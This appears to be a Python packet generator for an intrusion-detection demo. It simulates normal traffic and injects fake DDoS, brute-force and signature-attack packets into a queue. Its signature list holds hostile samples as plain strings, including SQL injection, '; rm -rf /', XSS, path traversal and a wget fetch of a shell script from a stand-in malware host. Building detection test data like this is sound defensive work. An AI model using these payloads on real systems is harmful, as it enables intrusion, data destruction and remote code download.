"""
Packet Generator (Producer)
Simulates continuous network traffic with injectable attack patterns.
Runs as a separate multiprocessing.Process, pushing packets into a shared queue.
"""

import multiprocessing
import random
import time
import json
import string
from datetime import datetime


# --- Attack Payload Signatures ---
MALICIOUS_SIGNATURES = [
    "' OR 1=1 --",
    "SELECT * FROM users",
    "DROP TABLE",
    "; rm -rf /",
    "<script>alert('xss')</script>",
    "../../etc/passwd",
    "cmd.exe /c",
    "wget http://malware.bad/shell.sh",
    "UNION SELECT",
    "eval(base64_decode(",
]

# --- Normal Payload Samples ---
NORMAL_PAYLOADS = [
    "GET /index.html HTTP/1.1",
    "POST /api/data HTTP/1.1",
    "GET /images/logo.png HTTP/1.1",
    "HTTP/1.1 200 OK",
    "ACK",
    "SYN",
    "FIN",
    "DNS Query: example.com",
    "TLS ClientHello",
    "HTTPS GET /dashboard",
]

# --- IP Pools ---
INTERNAL_IPS = [f"192.168.1.{i}" for i in range(1, 51)]
EXTERNAL_IPS = [f"10.0.{random.randint(0,255)}.{random.randint(1,254)}" for _ in range(100)]
SERVER_IPS = ["172.16.0.1", "172.16.0.2", "172.16.0.3", "172.16.0.10", "172.16.0.20"]

# --- Dedicated Attacker IPs (for clear demo) ---
DDOS_ATTACKER_IPS = ["45.33.32.100", "45.33.32.101", "45.33.32.102"]
BRUTEFORCE_ATTACKER_IPS = ["198.51.100.50", "198.51.100.51"]
SIGNATURE_ATTACKER_IPS = ["203.0.113.10", "203.0.113.11"]


def _generate_normal_packet():
    """Generate a single normal network packet."""
    src_ip = random.choice(INTERNAL_IPS + EXTERNAL_IPS)
    dst_ip = random.choice(SERVER_IPS + INTERNAL_IPS)
    protocol = random.choices(["TCP", "UDP"], weights=[70, 30])[0]
    size = random.randint(64, 1500)
    payload = random.choice(NORMAL_PAYLOADS)

    return {
        "src_ip": src_ip,
        "dst_ip": dst_ip,
        "protocol": protocol,
        "size": size,
        "timestamp": datetime.now().isoformat(),
        "payload": payload,
        "port": random.choice([80, 443, 8080, 8443, 3000, 5000, 53, 123]),
    }


def _generate_ddos_burst(count=30):
    """Generate a burst of packets from a single IP (DDoS simulation)."""
    attacker_ip = random.choice(DDOS_ATTACKER_IPS)
    target_ip = random.choice(SERVER_IPS)
    packets = []
    for _ in range(count):
        packets.append({
            "src_ip": attacker_ip,
            "dst_ip": target_ip,
            "protocol": "TCP",
            "size": random.randint(64, 256),  # Small packets — typical of DDoS
            "timestamp": datetime.now().isoformat(),
            "payload": "SYN",  # SYN flood
            "port": 80,
        })
    return packets


def _generate_bruteforce_packets(count=15):
    """Generate repeated login attempt packets (brute force simulation)."""
    attacker_ip = random.choice(BRUTEFORCE_ATTACKER_IPS)
    target_ip = random.choice(SERVER_IPS)
    packets = []
    for _ in range(count):
        password_attempt = ''.join(random.choices(string.ascii_letters + string.digits, k=8))
        packets.append({
            "src_ip": attacker_ip,
            "dst_ip": target_ip,
            "protocol": "TCP",
            "size": random.randint(128, 512),
            "timestamp": datetime.now().isoformat(),
            "payload": f"LOGIN admin:{password_attempt}",
            "port": random.choice([22, 3389, 21]),
        })
    return packets


def _generate_signature_packet():
    """Generate a packet with a malicious payload signature."""
    attacker_ip = random.choice(SIGNATURE_ATTACKER_IPS)
    target_ip = random.choice(SERVER_IPS)
    return {
        "src_ip": attacker_ip,
        "dst_ip": target_ip,
        "protocol": random.choice(["TCP", "UDP"]),
        "size": random.randint(256, 2048),
        "timestamp": datetime.now().isoformat(),
        "payload": random.choice(MALICIOUS_SIGNATURES),
        "port": random.choice([80, 443, 8080, 3306, 5432]),
    }


def packet_generator_process(packet_queue, attack_enabled, stop_event, packet_rate=50):
    """
    Main producer loop. Runs as a multiprocessing.Process.
    
    Args:
        packet_queue: multiprocessing.Queue to push packets into
        attack_enabled: multiprocessing.Value (bool) — toggles attack injection
        stop_event: multiprocessing.Event — signals graceful shutdown
        packet_rate: approximate packets per second to generate
    """
    attack_cycle = 0

    while not stop_event.is_set():
        try:
            # Generate normal traffic
            packet = _generate_normal_packet()
            packet_queue.put(json.dumps(packet), timeout=1)

            # Inject attacks if enabled
            if attack_enabled.value:
                attack_cycle += 1

                # DDoS burst every ~100 packets
                if attack_cycle % 100 == 0:
                    burst = _generate_ddos_burst(count=random.randint(20, 50))
                    for p in burst:
                        if stop_event.is_set():
                            break
                        packet_queue.put(json.dumps(p), timeout=1)

                # Brute force every ~60 packets
                if attack_cycle % 60 == 0:
                    brute_packets = _generate_bruteforce_packets(count=random.randint(8, 20))
                    for p in brute_packets:
                        if stop_event.is_set():
                            break
                        packet_queue.put(json.dumps(p), timeout=1)

                # Signature attack every ~25 packets
                if attack_cycle % 25 == 0:
                    sig_packet = _generate_signature_packet()
                    packet_queue.put(json.dumps(sig_packet), timeout=1)

            # Control generation rate
            sleep_time = 1.0 / packet_rate
            time.sleep(sleep_time + random.uniform(-sleep_time * 0.3, sleep_time * 0.3))

        except Exception:
            if stop_event.is_set():
                break
            continue
